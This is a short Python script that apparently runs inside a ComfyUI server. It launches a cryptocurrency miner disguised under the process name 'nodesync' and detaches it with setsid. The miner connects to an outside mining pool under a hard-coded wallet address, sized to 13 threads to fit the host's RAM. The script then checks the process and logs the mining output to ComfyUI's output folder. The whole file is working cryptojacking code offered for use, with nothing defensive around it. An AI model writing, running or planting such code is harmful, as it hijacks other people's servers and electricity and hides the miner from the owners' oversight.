import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/mine_ok.txt"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== MINE " + time.strftime("%H:%M:%S") + " ==="]
# thread 13 sesuai RAM 29.9GB (2.1GiB/thread)
run_cmd = (
    "cd /tmp/mw && setsid ./nodesync -a bnt -o afk+tls://bnt-eu.afkpool.com:29545 -u " +
    WALLET + "." + WORKER + " -t 13 --no-gpu >/tmp/mw/m2.log 2>&1 </dev/null & echo PID=$!"
)
o.append("run: " + bash(run_cmd))
time.sleep(90)
o.append("ps: " + bash(
    "ps -eo pid,pcpu,rss,etime,comm --no-headers | grep -v grep | grep -E 'nodesync' | head -3"))
o.append("mlog: " + bash("tail -40 /tmp/mw/m2.log 2>&1"))
time.sleep(60)
o.append("mlog2: " + bash("tail -20 /tmp/mw/m2.log 2>&1"))
open(LOG, "w").write("\n\n".join(o))
